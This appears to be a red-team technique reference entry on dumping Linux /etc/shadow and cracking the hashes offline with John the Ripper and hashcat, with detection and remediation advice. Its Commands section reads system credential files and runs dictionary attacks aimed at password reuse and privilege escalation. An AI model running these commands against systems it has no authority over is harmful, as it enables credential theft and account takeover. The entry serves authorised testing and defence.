---
id: CA-SHADOW-CRACK
title: "Linux /etc/shadow Dump & Offline Password Cracking"
category: credential-access
attack: ["T1003.008", "T1110.002"]
platforms: ["linux"]
tags: ["hashcat", "john", "unshadow", "yescrypt"]
tools: ["john", "hashcat", "unshadow"]
risk: low
---
# Linux /etc/shadow Dump & Offline Password Cracking

> **ATT&CK:** T1003.008, T1110.002 · **Category:** Credential Access · **Platforms:** linux · **OPSEC risk:** low

## Overview

On Linux, local account password hashes live in /etc/shadow (readable only by root), paired with usernames in /etc/passwd. After gaining root or an arbitrary-file-read as root, you exfiltrate these and crack them offline to recover plaintext passwords for reuse/privilege escalation and to demonstrate weak password policy. Cracking happens off the target, so it is nearly silent on the host.

## Commands

```bash
# Merge passwd + shadow into John the Ripper's input format.
unshadow /etc/passwd /etc/shadow > unshadowed.txt
# Dictionary attack with John; it auto-detects the hash format.
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt
# Force the format for $6$ (sha512crypt) hashes.
john --format=sha512crypt --wordlist=<WORDLIST> unshadowed.txt
# Crack $6$ sha512crypt with hashcat (mode 1800).
hashcat -m 1800 -a 0 hashes.txt <WORDLIST>
# Crack $1$ md5crypt (mode 500); $5$ sha256crypt is mode 7400.
hashcat -m 500 -a 0 hashes.txt <WORDLIST>
# $y$ yescrypt is the default on current Debian/Ubuntu/Fedora; crack it with John the Ripper (jumbo, built against libxcrypt) via the system crypt(3) format. hashcat has no stable yescrypt hash-mode, so do not expect a -m value for $y$.
john --format=crypt --wordlist=<WORDLIST> unshadowed.txt
# Display passwords already cracked in the John pot file.
john --show unshadowed.txt
```

## Detection & OPSEC

Cracking is entirely offline and produces no telemetry on the target. On-host signal is limited to the privileged read of /etc/shadow: with the Linux audit subsystem configured, an auditd watch (-w /etc/shadow -p r) produces SYSCALL/PATH records naming the reading process and UID, and file-integrity monitors (AIDE, Tripwire, osquery) flag access or copies. Exfiltration of the file is the main network indicator. Absent auditd/FIM on that path, the activity is low-signal.

## Remediation

Ensure a strong, slow hash scheme with high cost (yescrypt or sha512crypt with sufficient rounds; set in /etc/login.defs and PAM). Enforce password quality with pam_pwquality/pam_passwdqc and lockout with pam_faillock. Keep /etc/shadow at 0640 root:shadow, restrict root/sudo, and add an auditd watch on /etc/shadow plus FIM to alert on reads and changes. Prefer centralized auth with MFA and discourage password reuse across hosts.

## References

- https://attack.mitre.org/techniques/T1003/008/
- https://hashcat.net/wiki/doku.php?id=example_hashes
- https://www.openwall.com/john/doc/

